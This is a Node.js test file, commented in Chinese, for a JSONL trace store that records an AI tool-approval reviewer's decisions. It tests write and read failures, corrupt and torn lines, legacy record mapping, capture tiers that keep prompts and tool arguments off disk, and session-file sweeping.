// runtime-records.test.mjs — 审查记录存储（design §8.4—§8.6；需求 §7）。
import assert from 'node:assert/strict';
import { appendFileSync, existsSync, mkdirSync, mkdtempSync, readFileSync, readdirSync, rmSync, statSync, utimesSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { test } from 'node:test';
import { SCHEMA_VERSION } from '../lib/core/constants.js';
import { createLifecycle } from '../lib/core/lifecycle.js';
import { createFsTools } from '../lib/core/fs-tools.js';
import { createPathBoundary } from '../lib/core/path-boundary.js';
import { investigationEntryOf } from '../lib/core/reviewer.js';
import { RECORD_BIG_ROW_WAIT_MS, RECORD_BUFFER_LIMITS, RECORD_RETRY_DELAY_MS, RECORD_FIELDS, OUTLET_OBJECT_FIELDS, clipText, createTraceStore, fileWritersSnapshot, keyOf, resetRecordBuffer, reviewIdOf, runWithFileWriteQueue } from '../lib/runtime/trace-store.js';
import { TYPERT } from '../typert.host.js';
import { RATIONALE_MAX_CHARS } from '../lib/core/output-contract.js';
import { createRuntime, argsSummaryOf } from '../lib/runtime/runtime.js';
import { fakeClock, harness } from './helpers/runtime-harness.mjs';
import { memFs } from './helpers/core-fs.mjs';

/** 建立临时记录根。 */
function makeDir(t) {
  const dir = mkdtempSync(join(tmpdir(), 'afm-rec-'));
  // Windows 上异步写入可能仍持有句柄，清理时偶发 ENOTEMPTY；带重试的重建不影响任何断言。
  t.after(() => rmSync(dir, { recursive: true, force: true, maxRetries: 10, retryDelay: 50 }));
  return dir;
}

const entry = (overrides = {}) => ({
  kind: 'review',
  sessionId: 's1',
  approvalId: 'a1',
  callId: 'c1',
  toolName: 'pwsh',
  origin: 'main',
  requestedMode: 'workspace-write',
  requestReason: '构建',
  toolArgsSummary: 'npm run build',
  startedAt: 1000,
  stage: 'reviewing',
  modelOutcome: 'allow',
  risk: 'low',
  rationale: '委托范围内',
  ...overrides,
});

test('写入失败：不抛错、返回 false、内存行标未持久化，flush 如实报告', async (t) => {
  const dir = makeDir(t);
  const blocker = join(dir, 'blocker');
  writeFileSync(blocker, 'not a directory', 'utf8');
  const store = createTraceStore({ dir: blocker });
  assert.equal((await store.init()).ok, false, '记录根不可建按不可用报告');
  assert.equal(await store.record(entry({ kind: 'settle', finalOutcome: 'allowed-once', decisionSource: 'model' })), false);
  const listed = await store.list('s1');
  assert.equal(listed.status, 'ok', '读路径仍能返回内存内容');
  assert.equal(listed.records.length, 1);
  assert.equal(listed.records[0].unpersisted, true, '写失败标未持久化');
  assert.equal(listed.hasUnpersisted, true);
  const flushed = await store.flush();
  assert.equal(flushed.ok, false);
  assert.equal(flushed.unpersisted, 1);
});

test('全新 home 首笔并发记录：写入前建目录，首条不因 init 竞态丢失', async (t) => {
  const root = makeDir(t);
  const dir = join(root, 'fresh', 'reviews');
  const store = createTraceStore({ dir });
  const [first, second] = await Promise.all([
    store.record(entry({ sessionId: 's1', approvalId: 'a1' })),
    store.record(entry({ sessionId: 's2', approvalId: 'a2' })),
  ]);
  assert.equal(first, true);
  assert.equal(second, true);
  await store.flush();
  for (const [sessionId, approvalId] of [['s1', 'a1'], ['s2', 'a2']]) {
    const listed = await store.list(sessionId);
    assert.equal(listed.status, 'ok');
    assert.equal(listed.records.length, 1);
    assert.equal(listed.records[0].approvalId, approvalId);
    assert.equal(listed.records[0].unpersisted, false, '首条记录应已持久化');
  }
  assert.deepEqual(readdirSync(dir).filter((name) => name.endsWith('.jsonl')).sort(), ['s1.jsonl', 's2.jsonl']);
});

test('读取失败不显示为空：会话文件不可读时列表与详情都返回 failed', async (t) => {
  const dir = makeDir(t);
  mkdirSync(join(dir, 's1.jsonl'));
  const store = createTraceStore({ dir });
  await store.init();
  const listed = await store.list('s1');
  assert.equal(listed.status, 'failed');
  assert.equal(listed.reason, 'read-failed');
  const detail = await store.detail('s1', 'a1');
  assert.equal(detail.status, 'failed');
  assert.equal(detail.record, null);
});

test('部分可读：损坏行跳过并标 partial，有效行照常可读；缺失详情为 not-found', async (t) => {
  const dir = makeDir(t);
  const store = createTraceStore({ dir });
  await store.init();
  assert.equal(await store.record(entry()), true);
  assert.equal(await store.record(entry({ kind: 'settle', endedAt: 2000, finalOutcome: 'allowed-once', decisionSource: 'model' })), true);
  await store.flush();
  writeFileSync(join(dir, 's1.jsonl'), `${JSON.stringify({ reviewId: 's1:c1:review:a1', schemaVersion: 2, approvalId: 'a1', kind: 'review', finalOutcome: 'allowed-once' })}\n{broken\n`, 'utf8');
  const fresh = createTraceStore({ dir });
  const listed = await fresh.list('s1');
  assert.equal(listed.status, 'partial');
  assert.equal(listed.records.length, 1, '有效行仍可读');
  assert.equal((await fresh.detail('s1', 'a1')).status, 'partial');
  assert.equal((await fresh.detail('s1', 'missing')).status, 'partial', '部分可读不能确认缺失');
  const healthy = makeDir(t);
  const clean = createTraceStore({ dir: healthy });
  assert.equal((await clean.detail('s1', 'missing')).status, 'not-found', '干净文件里确认缺失');
});

test('跳过的链接计数落盘后原样读回：现行记录的合并字段与 alpha.6 记录的两个分类字段互不合并、不改写', async (t) => {
  // 现行路径走一遍真实代码：search_files 遍历遇到一个目录链接与一个文件链接，按目录项识别后不跟随、
  // 不探查目标，审查器只把合并计数 symlinksSkipped 写进调查摘要，再由存储落盘。
  const dir = makeDir(t);
  const fs = memFs(
    { '/w/src/a.ts': 'needle here\n', '/w/dir/target.txt': 'needle dir\n' },
    { symlinkDirs: { '/w/src/linkdir': '/w/dir' }, symlinkFiles: ['/w/src/link.txt'] },
  );
  // 普通子项的 type/size 在 Node 侧用 lstat 取；内存替身没有真实目录，按同一映射提供 Stats 形态。
  const nodeLstat = async (absolute) => {
    const info = await fs.lstat(absolute);
    if (info === undefined) throw Object.assign(new Error('ENOENT'), { code: 'ENOENT' });
    return { isSymbolicLink: () => false, isDirectory: () => info.type === 'directory', isFile: () => info.type === 'file', size: info.size };
  };
  // POSIX 路径按设计 §4.4 先判挂载类别；测试注入本机根挂载，避免测试宿主不是 Linux 时读不到挂载表。
  const pathBoundary = createPathBoundary({ platform: 'linux', cwd: { known: true, path: '/w' }, mountTable: new Map([['/', 'ext4']]) });
  const tools = createFsTools({ fs, platform: 'linux', cwd: { known: true, path: '/w' }, dirEntries: fs.dirents, nodeLstat, pathBoundary });
  const found = await tools.execute('search_files', { path: '/w/src', query: 'needle' });
  assert.equal(found.symlinksSkipped, 2, '目录链接与文件链接各计一次');
  const summaryEntry = investigationEntryOf('search_files', { isError: false, payload: found });
  assert.deepEqual(summaryEntry.skipped, { symlinksSkipped: 2 });
  const store = createTraceStore({ dir });
  await store.init();
  assert.equal(await store.record(entry({ approvalId: 'a1', capture: 'summary', investigation: { rounds: 1, calls: 1, failures: 0, tools: [summaryEntry] } })), true);
  assert.equal(await store.record(entry({ kind: 'settle', approvalId: 'a1', endedAt: 2000, finalOutcome: 'allowed-once', decisionSource: 'model', capture: 'summary' })), true);
  await store.flush();
  // alpha.6 及更早版本写下的行：文件格式相同（schemaVersion 2），调查摘要的 skipped 分文件与目录两个计数，
  // 键的先后是当时的写入顺序。按原样写入同一会话文件。
  const oldSkipped = { filesSkippedLarge: 1, symlinkFilesSkipped: 2, symlinkDirsSkipped: 1 };
  const oldBase = { sessionId: 's1', callId: 'c0', toolName: 'pwsh', origin: 'main', capture: 'summary', persisted: true, schemaVersion: 2 };
  appendFileSync(join(dir, 's1.jsonl'), `${[
    { ...oldBase, reviewId: 's1:c0:review:a0', kind: 'review', approvalId: 'a0', startedAt: 1000, stage: 'reviewing', modelOutcome: 'allow', risk: 'low', rationale: '范围内', investigation: { rounds: 1, calls: 1, failures: 0, tools: [{ name: 'search_files', status: 'ok', truncated: true, skipped: oldSkipped, range: { files: 12, total: 1 } }] } },
    { ...oldBase, reviewId: 's1:c0:settle:a0', kind: 'settle', approvalId: 'a0', startedAt: 1000, endedAt: 1500, finalOutcome: 'allowed-once', decisionSource: 'model' },
  ].map((row) => JSON.stringify(row)).join('\n')}\n`, 'utf8');
  // 换一个新的存储实例从磁盘读回：读取器不解释 skipped 里的键，两种形态都原样交给记录视图。
  const fresh = createTraceStore({ dir });
  await fresh.init();
  const current = (await fresh.detail('s1', 'a1')).record;
  assert.equal(current.schemaVersion, SCHEMA_VERSION, '前置：现行记录与旧记录是同一格式版本，格式版本不区分这两种形态');
  assert.deepEqual(current.investigation.tools[0].skipped, { symlinksSkipped: 2 }, '现行记录只有合并计数');
  const old = (await fresh.detail('s1', 'a0')).record;
  assert.deepEqual(old.investigation.tools[0].skipped, oldSkipped, 'alpha.6 记录的两个分类字段连同键序都保留');
  assert.equal(Object.hasOwn(old.investigation.tools[0].skipped, 'symlinksSkipped'), false, '读取器不给旧记录补合并项');
});

test('ISS-647：材料缺口随记录落盘并原样读回；旧记录没有该字段时不补', async (t) => {
  const dir = makeDir(t);
  const store = createTraceStore({ dir });
  await store.init();
  const contextGaps = {
    notes: [{ key: 'agents-file-missing', code: 'ENOENT' }],
    readFailures: [{ kind: 'session-read', role: 'root', reason: 'window-failed' }],
  };
  assert.equal(await store.record(entry({ contextGaps })), true);
  assert.equal(await store.record(entry({ kind: 'settle', endedAt: 2000, finalOutcome: 'allowed-once', decisionSource: 'model', contextGaps: undefined })), true);
  await store.flush();
  const fresh = createTraceStore({ dir });
  await fresh.init();
  assert.deepEqual((await fresh.detail('s1', 'a1')).record.contextGaps, contextGaps, '缺口的说明与读取失败原样保存');
  // 旧记录没有这个字段：读取器不补空对象，详情里保持缺席。
  appendFileSync(join(dir, 's1.jsonl'), `${JSON.stringify(diskReview('a-old'))}\n${JSON.stringify(diskSettle('a-old'))}\n`, 'utf8');
  const old = await fresh.detail('s1', 'a-old');
  assert.equal(Object.hasOwn(old.record, 'contextGaps'), false, '旧记录不补材料缺口');
});

// ── ISS-562：读取结果三态——已确证未记录／部分可读／完全读不到 ──────────────────

/** 直接落盘的行（不经 record()，用来构造损坏与撕裂形态）。 */
const diskReview = (approvalId, extra = {}) => ({ reviewId: `s1:c1:review:${approvalId}`, schemaVersion: SCHEMA_VERSION, kind: 'review', sessionId: 's1', approvalId, callId: 'c1', toolName: 'pwsh', startedAt: 1000, stage: 'reviewing', modelOutcome: 'allow', risk: 'low', ...extra });
const diskSettle = (approvalId, extra = {}) => ({ reviewId: `s1:c1:settle:${approvalId}`, schemaVersion: SCHEMA_VERSION, kind: 'settle', sessionId: 's1', approvalId, callId: 'c1', startedAt: 1000, endedAt: 2000, finalOutcome: 'allowed-once', decisionSource: 'model', ...extra });
const jsonl = (...rows) => rows.map((row) => `${JSON.stringify(row)}\n`).join('');

test('ISS-562 已确证未记录：整文件读到且无损坏时 readState=complete，缺结算行即确认未记录，missing 为空；not-found 保持原形态', async (t) => {
  const dir = makeDir(t);
  writeFileSync(join(dir, 's1.jsonl'), jsonl(diskReview('a1')), 'utf8');
  const store = createTraceStore({ dir });
  const listed = await store.list('s1');
  assert.equal(listed.status, 'ok');
  assert.equal(listed.readState, 'complete');
  assert.equal(listed.damagedLines, 0);
  assert.equal(listed.tornLastLine, false);
  assert.equal(listed.records[0].finalOutcome, null);
  assert.equal(listed.records[0].modelOutcome, 'allow');
  const detail = await store.detail('s1', 'a1');
  assert.equal(detail.status, 'ok');
  assert.equal(detail.readState, 'complete', '无损坏：缺席是确认未记录，不是无法确认');
  assert.deepEqual(detail.missing, []);
  assert.equal(detail.record.finalOutcome, null);
  assert.equal(detail.record.modelOutcome, 'allow');
  // 整文件读到且无损坏才确认缺失；该形态被 bridge 层 deepEqual 钉死，不带新字段。
  assert.deepEqual(await store.detail('s1', 'zzz'), { status: 'not-found', record: null });
});

test('ISS-562 损坏末行：结算行撕裂时 readState=partial、tornLastLine=true，模型结论／阶段／时间保留，missing 列 settle；撕裂属于别的审批时已读到的终态照常保留', async (t) => {
  const dir = makeDir(t);
  // a1 的结算行写到一半被打断：无闭括号、无换行。前面留 a0 一条完整记录作对照。
  const tornSettle = '{"reviewId":"s1:c1:settle:a1","schemaVersion":2,"kind":"settle","approvalId":"a1","finalOutcome":"allow';
  writeFileSync(join(dir, 's1.jsonl'), `${jsonl(diskSettle('a0'))}${jsonl(diskReview('a1'))}${tornSettle}`, 'utf8');
  const store = createTraceStore({ dir });
  const detail = await store.detail('s1', 'a1');
  assert.equal(detail.status, 'partial');
  assert.equal(detail.readState, 'partial', '末行不全：结算行可能就在残迹里，只能说无法确认');
  assert.equal(detail.tornLastLine, true, '末行不全独立标出');
  assert.equal(detail.damagedLines, 1, '残迹解析失败，同时计入损坏行（与 corrupt-lines 事件同口径）');
  assert.equal(detail.reason, 'corrupt-lines', '旧字段沿用：损坏行优先于撕裂作为降级码');
  assert.deepEqual(detail.missing, ['settle']);
  assert.equal(detail.record.finalOutcome, null);
  assert.equal(detail.record.modelOutcome, 'allow', '已读到的模型结论保留');
  assert.equal(detail.record.stage, 'reviewing', '已读到的阶段保留');
  assert.equal(detail.record.startedAt, 1000, '已读到的时间保留');
  const listed = await store.list('s1');
  assert.equal(listed.readState, 'partial');
  assert.equal(listed.tornLastLine, true);
  assert.equal(listed.damagedLines, 1);
  assert.deepEqual(listed.records.map((row) => row.approvalId), ['a0', 'a1'], 'a0 完整、a1 只剩审查行');

  // 撕裂的是 a2 的审查行：a1 的审查与结算都完整，终态照常保留，missing 为空，但文件仍按 partial 报告。
  const other = makeDir(t);
  writeFileSync(join(other, 's1.jsonl'), `${jsonl(diskReview('a1'), diskSettle('a1'))}{"reviewId":"s1:c1:review:a2","kind":"rev`, 'utf8');
  const store2 = createTraceStore({ dir: other });
  const kept = await store2.detail('s1', 'a1');
  assert.equal(kept.readState, 'partial');
  assert.equal(kept.tornLastLine, true);
  assert.deepEqual(kept.missing, [], 'a1 两类行都在：没有无法确认的部分');
  assert.equal(kept.record.finalOutcome, 'allowed-once', '已读到的终态保留');
  assert.equal(kept.record.modelOutcome, 'allow');
});

test('ISS-562 中间行损坏：损坏行跳过、其余可读内容保留，readState=partial、damagedLines 计数、tornLastLine=false；只影响结算行丢失的审批', async (t) => {
  const dir = makeDir(t);
  // a1 的结算行整行损坏（在中间），a2 两条完整行在其后。
  writeFileSync(join(dir, 's1.jsonl'), `${jsonl(diskReview('a1'))}{broken\n${jsonl(diskReview('a2'), diskSettle('a2'))}`, 'utf8');
  const store = createTraceStore({ dir });
  const lost = await store.detail('s1', 'a1');
  assert.equal(lost.status, 'partial');
  assert.equal(lost.readState, 'partial');
  assert.equal(lost.damagedLines, 1);
  assert.equal(lost.tornLastLine, false, '中间行损坏不是末行不全');
  assert.deepEqual(lost.missing, ['settle']);
  assert.equal(lost.record.finalOutcome, null);
  assert.equal(lost.record.modelOutcome, 'allow', '模型结论保留');
  const intact = await store.detail('s1', 'a2');
  assert.equal(intact.readState, 'partial', '文件级事实同报');
  assert.equal(intact.damagedLines, 1);
  assert.deepEqual(intact.missing, [], 'a2 两类行都在');
  assert.equal(intact.record.finalOutcome, 'allowed-once');
  const listed = await store.list('s1');
  assert.equal(listed.status, 'partial');
  assert.equal(listed.readState, 'partial');
  assert.equal(listed.damagedLines, 1);
  assert.equal(listed.tornLastLine, false);
  assert.deepEqual(listed.records.map((row) => row.approvalId), ['a1', 'a2'], '损坏行不挡其余可读行');
  // 旧 maxRecords=0 不再跳过读取：列表仍从文件读全部可读条目，完整度按实际读到的损坏事实报告（ISS-666）。
  const noWindow = createTraceStore({ dir, maxRecords: 0 });
  const all = await noWindow.list('s1');
  assert.deepEqual(all.records.map((row) => row.approvalId), ['a1', 'a2']);
  assert.equal(all.readState, 'partial');
  assert.equal(all.damagedLines, 1);
  assert.equal(all.tornLastLine, false);
});

test('ISS-562 完全读不到：readState=unreadable，不带 damagedLines／tornLastLine；磁盘不可读期间内存行的事实保留，缺席结算列为无法确认', async (t) => {
  const dir = makeDir(t);
  mkdirSync(join(dir, 's1.jsonl'));
  const store = createTraceStore({ dir });
  await store.init();
  const listed = await store.list('s1');
  assert.equal(listed.status, 'failed');
  assert.equal(listed.readState, 'unreadable');
  assert.equal(listed.reason, 'read-failed');
  assert.equal('damagedLines' in listed, false, '什么都没读到，没有可报的损坏行数');
  assert.equal('tornLastLine' in listed, false);
  const absent = await store.detail('s1', 'a1');
  assert.equal(absent.status, 'failed');
  assert.equal(absent.readState, 'unreadable');
  assert.equal(absent.record, null);
  assert.equal('damagedLines' in absent, false);
  assert.equal('missing' in absent, false, '没有记录就没有可列的缺失项');
  // 磁盘不可读期间到达的记录：写入同样失败，内存行保留事实并标未持久化；结算行在不可读的磁盘上，无法确认。
  assert.equal(await store.record(entry()), false, '追加到目录占位的路径失败');
  const kept = await store.detail('s1', 'a1');
  assert.equal(kept.status, 'failed');
  assert.equal(kept.readState, 'unreadable');
  assert.equal(kept.record.modelOutcome, 'allow', '内存行的事实保留');
  assert.equal(kept.record.unpersisted, true);
  assert.equal(kept.record.finalOutcome, null);
  assert.deepEqual(kept.missing, ['settle'], '磁盘读不到，不能确认结算行没记过');
});

test('ISS-562 重读恢复：读失败不在登记项里缓存，同一实例下一次读取按实况恢复为 complete 或 partial，失败标记不残留', async (t) => {
  const dir = makeDir(t);
  mkdirSync(join(dir, 's2.jsonl'));
  mkdirSync(join(dir, 's3.jsonl'));
  const store = createTraceStore({ dir });
  assert.equal((await store.list('s2')).readState, 'unreadable', '前置：目录占位读不到');
  assert.equal((await store.list('s3')).readState, 'unreadable');
  // s2 恢复为干净文件：complete，失败标记清除。
  rmSync(join(dir, 's2.jsonl'), { recursive: true, force: true });
  writeFileSync(join(dir, 's2.jsonl'), jsonl(diskReview('a1'), diskSettle('a1')), 'utf8');
  const recovered = await store.list('s2');
  assert.equal(recovered.status, 'ok');
  assert.equal(recovered.readState, 'complete', '同一实例重读即恢复，不需要重启或等待回收');
  assert.equal(recovered.damagedLines, 0);
  assert.equal(recovered.tornLastLine, false);
  assert.equal(recovered.records[0].finalOutcome, 'allowed-once');
  const detail = await store.detail('s2', 'a1');
  assert.equal(detail.status, 'ok');
  assert.deepEqual(detail.missing, []);
  // s3 恢复为带损坏行的文件：partial（不是继续 unreadable，也不是误报 complete）。
  rmSync(join(dir, 's3.jsonl'), { recursive: true, force: true });
  writeFileSync(join(dir, 's3.jsonl'), `${jsonl(diskReview('a1'))}{broken\n`, 'utf8');
  const partial = await store.list('s3');
  assert.equal(partial.status, 'partial');
  assert.equal(partial.readState, 'partial');
  assert.equal(partial.damagedLines, 1);
  assert.equal(partial.tornLastLine, false);
  const partialDetail = await store.detail('s3', 'a1');
  assert.deepEqual(partialDetail.missing, ['settle']);
});

test('ISS-562 切换会话：同一审批 id 在两个会话里各自读取，损坏事实按会话独立，并发与迟到回复不串会话', async (t) => {
  const dir = makeDir(t);
  // s1 丢了 a1 的结算行（中间行损坏）；s2 的 a1 完整且结论不同。两个会话用同一审批 id。
  writeFileSync(join(dir, 's1.jsonl'), `${jsonl(diskReview('a1', { modelOutcome: 'allow' }))}{broken\n`, 'utf8');
  writeFileSync(join(dir, 's2.jsonl'), jsonl(
    { ...diskReview('a1', { modelOutcome: 'deny', sessionId: 's2' }), reviewId: 's2:c1:review:a1' },
    { ...diskSettle('a1', { finalOutcome: 'rejected', decisionSource: 'human', sessionId: 's2' }), reviewId: 's2:c1:settle:a1' },
  ), 'utf8');
  const store = createTraceStore({ dir });
  const expectedS1 = { readState: 'partial', damagedLines: 1, tornLastLine: false, missing: ['settle'] };
  const expectedS2 = { readState: 'complete', damagedLines: 0, tornLastLine: false, missing: [] };
  const assertS1 = (value) => {
    assert.equal(value.status, 'partial');
    assert.equal(value.readState, expectedS1.readState);
    assert.equal(value.damagedLines, expectedS1.damagedLines);
    assert.equal(value.tornLastLine, expectedS1.tornLastLine);
    assert.deepEqual(value.missing, expectedS1.missing);
    assert.equal(value.record.finalOutcome, null);
    assert.equal(value.record.modelOutcome, 'allow');
    assert.equal(value.record.sessionId, 's1');
  };
  const assertS2 = (value) => {
    assert.equal(value.status, 'ok');
    assert.equal(value.readState, expectedS2.readState);
    assert.equal(value.damagedLines, expectedS2.damagedLines);
    assert.equal(value.tornLastLine, expectedS2.tornLastLine);
    assert.deepEqual(value.missing, expectedS2.missing);
    assert.equal(value.record.finalOutcome, 'rejected');
    assert.equal(value.record.modelOutcome, 'deny');
    assert.equal(value.record.sessionId, 's2');
  };
  // 两轮交错：先 s1 后 s2，再先 s2 后 s1；并发同时发出。结果只取决于会话键，与到达顺序无关。
  for (const order of [['s1', 's2'], ['s2', 's1']]) {
    const results = await Promise.all(order.map((sid) => store.detail(sid, 'a1')));
    assertS1(results[order.indexOf('s1')]);
    assertS2(results[order.indexOf('s2')]);
  }
  const [listS1, listS2] = await Promise.all([store.list('s1'), store.list('s2')]);
  assert.equal(listS1.readState, 'partial');
  assert.equal(listS1.damagedLines, 1);
  assert.equal(listS1.records[0].modelOutcome, 'allow');
  assert.equal(listS2.readState, 'complete');
  assert.equal(listS2.records[0].finalOutcome, 'rejected');
});

test('ISS-562 运行时组装：存储未接入时两个 trace 端点按 unreadable 报告，不与确认未记录混淆；接入后原样透传存储的三态', async (t) => {
  const runtime = createRuntime({
    config: { read: () => ({ ok: true, cfg: {} }) },
    lifecycle: createLifecycle({ stopWaitMs: 500 }),
    writeAudit: () => {},
    log: { warn: () => {} },
  });
  assert.deepEqual(await runtime.traceRecords('s1'), { status: 'failed', readState: 'unreadable', records: [], hasUnpersisted: false, reason: 'store-unavailable' });
  assert.deepEqual(await runtime.traceRecord('s1', 'a1'), { status: 'failed', readState: 'unreadable', record: null, reason: 'store-unavailable' });
  const dir = makeDir(t);
  writeFileSync(join(dir, 's1.jsonl'), `${jsonl(diskReview('a1'))}{broken\n`, 'utf8');
  const withStore = createRuntime({
    config: { read: () => ({ ok: true, cfg: {} }) },
    lifecycle: createLifecycle({ stopWaitMs: 500 }),
    recordsDir: dir,
    writeAudit: () => {},
    log: { warn: () => {} },
  });
  const detail = await withStore.traceRecord('s1', 'a1');
  assert.equal(detail.readState, 'partial');
  assert.deepEqual(detail.missing, ['settle']);
  assert.equal((await withStore.traceRecords('s1')).readState, 'partial');
});

test('旧记录：已知字段映射、退役字段不显示、标 legacy；不回写磁盘', async (t) => {
  const dir = makeDir(t);
  const legacy = {
    reviewId: 's1:c1:review:a-old',
    decision: 'allow',
    outcome: 'allowed-once',
    source: 'model',
    model: 'p/m',
    reason: '旧理由',
    escalation: 'workspace-write',
    subject: '旧命令',
    auth: 'high',
    retiredField: '不应显示',
  };
  writeFileSync(join(dir, 's1.jsonl'), `${JSON.stringify(legacy)}\n`, 'utf8');
  const store = createTraceStore({ dir });
  const listed = await store.list('s1');
  assert.equal(listed.status, 'ok');
  assert.equal(listed.records.length, 1);
  assert.equal(listed.records[0].legacy, true);
  assert.equal(listed.records[0].finalOutcome, 'allowed-once');
  assert.equal(listed.records[0].decisionSource, 'model');
  assert.equal(listed.records[0].modelOutcome, 'allow');
  assert.equal(listed.records[0].approvalId, 's1:c1:review:a-old');
  const detail = await store.detail('s1', 's1:c1:review:a-old');
  assert.equal(detail.status, 'ok');
  assert.equal(detail.record.rationale, '旧理由');
  assert.equal(detail.record.legacy, true);
  assert.equal(detail.record.retiredField, undefined, '退役字段不显示');
  const raw = readFileSync(join(dir, 's1.jsonl'), 'utf8');
  assert.equal(raw, `${JSON.stringify(legacy)}\n`, '读取不回写旧记录');
});

test('采集档：off 不采详情，summary 保留结果与理由，full 才写提示与原始回复', async (t) => {
  const dir = makeDir(t);
  const store = createTraceStore({ dir, capture: 'off' });
  await store.record(entry({ kind: 'settle', finalOutcome: 'allowed-once', decisionSource: 'model', prompt: 'P', output: 'O' }));
  await store.flush();
  let detail = await store.detail('s1', 'a1');
  assert.equal(detail.record.prompt, undefined, 'off 不采详情');
  assert.equal(detail.record.finalOutcome, 'allowed-once', '基础结果仍保留');
  const fullDir = makeDir(t);
  const full = createTraceStore({ dir: fullDir, capture: 'full' });
  await full.record(entry({ kind: 'settle', finalOutcome: 'allowed-once', decisionSource: 'model', prompt: 'P', input: 'I', reasoning: 'R', output: 'O' }));
  await full.flush();
  detail = await full.detail('s1', 'a1');
  assert.equal(detail.record.prompt, 'P');
  assert.equal(detail.record.output, 'O');
});

test('ISS-669：capture=summary/off 时提示、输入、推理、原始输出与压缩来源里的工具参数/续查结果不落盘；摘要仍能解释结果', async (t) => {
  const bodies = {
    prompt: 'SECRET-PROMPT-BODY',
    input: 'SECRET-INPUT-BODY',
    reasoning: 'SECRET-REASONING-BODY',
    output: 'SECRET-OUTPUT-BODY',
  };
  const compression = {
    label: 'Compacting review context',
    calls: [{ callSeq: 2, purpose: 'compression', outcome: 'adopted', tools: 'none' }],
    summaries: [{
      sources: [
        {
          kind: 'investigation-round', sessionId: 's1', role: 'current', round: 1, coverage: 'complete-round', gaps: [],
          resume: ['history_page scope=current eventSeq=1 offset=0'],
          calls: [{ id: 'call-1', name: 'read_file', arguments: '{"path":"C:/private/SECRET-PATH.txt","query":"SECRET-QUERY"}' }],
          continuations: [{ id: 'call-1', name: 'read_file', continuation: { path: 'C:/private/SECRET-PATH.txt', line: 7 } }],
        },
        { kind: 'material-block', sessionId: 's1', seq: 2, role: 'current', coverage: 'complete-block', gaps: [], resume: ['history_page scope=current eventSeq=2 offset=0'] },
      ],
      gaps: [],
      resume: ['history_page scope=current eventSeq=1 offset=0'],
      coverage: 'generated summary; program-supplied source map and resume points',
    }],
  };
  for (const tier of ['summary', 'off']) {
    const dir = makeDir(t);
    const store = createTraceStore({ dir, capture: tier });
    const reviewRow = entry({ kind: 'review', capture: tier, rationale: '委托范围内', ...bodies, compression });
    assert.equal(await store.record(reviewRow), true);
    assert.equal(await store.record(entry({
      kind: 'settle', capture: tier, finalOutcome: 'allowed-once', decisionSource: 'model', rationale: '委托范围内', ...bodies, compression,
    })), true);
    await store.flush();
    const raw = readFileSync(join(dir, 's1.jsonl'), 'utf8');
    for (const [field, text] of Object.entries(bodies)) {
      assert.equal(raw.includes(text), false, `${tier}：${field} 正文不落盘`);
    }
    assert.equal(raw.includes('SECRET-PATH') || raw.includes('SECRET-QUERY'), false, `${tier}：压缩来源不保存工具参数与续查结果正文`);
    const rows = raw.split('\n').filter(Boolean).map((line) => JSON.parse(line));
    const detail = await store.detail('s1', 'a1');
    assert.equal(detail.record.prompt, undefined);
    assert.equal(detail.record.input, undefined);
    assert.equal(detail.record.reasoning, undefined);
    assert.equal(detail.record.output, undefined);
    assert.equal(detail.record.finalOutcome, 'allowed-once', `${tier}：已保存的结果仍能解释发生了什么`);
    if (tier === 'off') {
      assert.equal(rows.some((row) => row.compression !== undefined), false, 'off 不保存压缩摘要');
      assert.equal(detail.record.compression, undefined);
      assert.equal(detail.record.rationale, undefined, 'off 不保存理由');
    } else {
      assert.equal(rows.every((row) => row.compression !== undefined), true, 'summary 保留压缩来源与范围');
      assert.equal(detail.record.rationale, '委托范围内', 'summary 保留能解释结果的理由');
      assert.equal(detail.record.compression.summaries[0].sources[0].calls[0].name, 'read_file');
      assert.equal(detail.record.compression.summaries[0].sources[0].calls[0].arguments, undefined, 'summary 不保存完整工具参数');
      assert.equal(detail.record.compression.summaries[0].sources[0].continuations, undefined, 'summary 不保存续查结果正文');
      assert.equal(detail.record.compression.summaries[0].sources[0].resume[0], 'history_page scope=current eventSeq=1 offset=0', '程序生成的来源定位仍可解释');
    }
  }
});

test('0/0 默认关闭两个磁盘清扫维度：已结束会话文件全部保留', async (t) => {
  const dir = makeDir(t);
  const old = new Date(Date.now() - 60 * 60 * 1000);
  for (const name of ['a', 'b', 'c']) {
    const file = join(dir, `${name}.jsonl`);
    writeFileSync(file, `{"reviewId":"${name}:x:review:1","schemaVersion":2,"approvalId":"1","kind":"review"}\n`, 'utf8');
    utimesSync(file, old, old);
  }
  const store = createTraceStore({ dir }); // 默认 diskKeepSessions=0, diskMaxBytes=0
  await store.init();
  const report = await store.sweep();
  assert.deepEqual(report.deleted, [], '0/0 不自动删除');
  assert.deepEqual(readdirSync(dir).filter((name) => name.endsWith('.jsonl')).sort(), ['a.jsonl', 'b.jsonl', 'c.jsonl']);
  const flushed = await store.flush();
  assert.equal(flushed.ok, true);
});

test('非零会话数上限：只删最旧已结束会话，保护活跃写入与新文件', async (t) => {
  const dir = makeDir(t);
  const old = new Date(Date.now() - 60 * 60 * 1000);
  const fresh = new Date();
  for (const [name, stamp] of [['a', old], ['b', old], ['c', old], ['d', fresh]]) {
    const file = join(dir, `${name}.jsonl`);
    writeFileSync(file, `{"reviewId":"${name}:x:review:1","schemaVersion":2,"approvalId":"1","kind":"review"}\n`, 'utf8');
    utimesSync(file, stamp, stamp);
  }
  const store = createTraceStore({ dir, diskKeepSessions: 2, isSessionLive: () => false });
  await store.init();
  const report = await store.sweep();
  const files = readdirSync(dir).filter((name) => name.endsWith('.jsonl')).sort();
  assert.equal(report.deleted.length, 1, '只删到上限');
  assert.ok(files.length === 3, `保留 d（新文件保护）与最新结束文件：${files}`);
  assert.ok(!files.includes('a.jsonl'), '最旧的 a 被删除');
});

test('旧读取上限不再生效：maxRecords=0 仍读历史条目，maxBytes 不裁剪详情，也都不删除磁盘', async (t) => {
  const dir = makeDir(t);
  const store = createTraceStore({ dir, maxRecords: 0 });
  await store.record(entry({ kind: 'settle', rationale: '完整理由', finalOutcome: 'allowed-once', decisionSource: 'model' }));
  await store.flush();
  const listed = await store.list('s1');
  assert.deepEqual(listed.records.map((row) => row.approvalId), ['a1'], '旧 0 值不再不读历史列表');
  assert.deepEqual(readdirSync(dir).filter((name) => name.endsWith('.jsonl')), ['s1.jsonl'], '磁盘记录保留');
  const store2 = createTraceStore({ dir, maxBytes: 0 });
  const detail = await store2.detail('s1', 'a1');
  assert.equal(detail.record.finalOutcome, 'allowed-once');
  assert.equal(detail.record.rationale, '完整理由');
});

